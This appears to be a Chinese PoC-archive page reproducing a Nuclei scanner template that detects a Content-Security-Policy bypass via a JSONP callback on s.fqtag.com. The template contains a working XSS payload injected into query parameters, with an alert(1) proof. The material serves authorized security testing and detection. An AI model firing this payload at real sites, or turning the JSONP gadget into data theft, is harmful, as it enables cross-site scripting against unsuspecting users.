---
title: 'fqtag-s-csp-bypass: Content-Security-Policy Bypass - FQTag S'
cve: ''
severity: 中危
type: ''
vendor: ''
product: fqtag
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/fqtag-s-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/cyPMxSdj3AbCx9RckS_nOb3HabRhNT4Mh9bN6HlNyrbbRKy_VuN3D5QdxYrRfWy7wdcXF5qjLfKACPMIsl7L_TF4uCQpVgqgru3YdM8f3xrG
references:
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-fqtag-query_26657
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/renniepak/CSPBypass/blob/main/data.tsv
---

# fqtag-s-csp-bypass: Content-Security-Policy Bypass - FQTag S

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cyPMxSdj3AbCx9RckS_nOb3HabRhNT4Mh9bN6HlNyrbbRKy_VuN3D5QdxYrRfWy7wdcXF5qjLfKACPMIsl7L_TF4uCQpVgqgru3YdM8f3xrG) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：fqtag
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: fqtag-s-csp-bypass

info:
  name: Content-Security-Policy Bypass - FQTag S
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,fqtag-s,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "fqtag.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: fqtag_s_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://s.fqtag.com/b?callback=alert(1)"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "fqtag_s_csp_xss == true"
# digest: 4a0a00473045022100fbfddddb70b7e551939b7edf3df6320a7144b5f3b1874a79ab1395bca894c04402200260751bf9774a9ae566f908e9e16641ad08375b16ec038d8a8f5746e2feb90f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_fqtag-s-csp-bypass-content-security-policy-bypass-fqtag-s.yaml`](../../pocs/2025/2025_fqtag-s-csp-bypass-content-security-policy-bypass-fqtag-s.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/fqtag-s-csp-bypass.yaml
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-fqtag-query_26657
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/renniepak/CSPBypass/blob/main/data.tsv
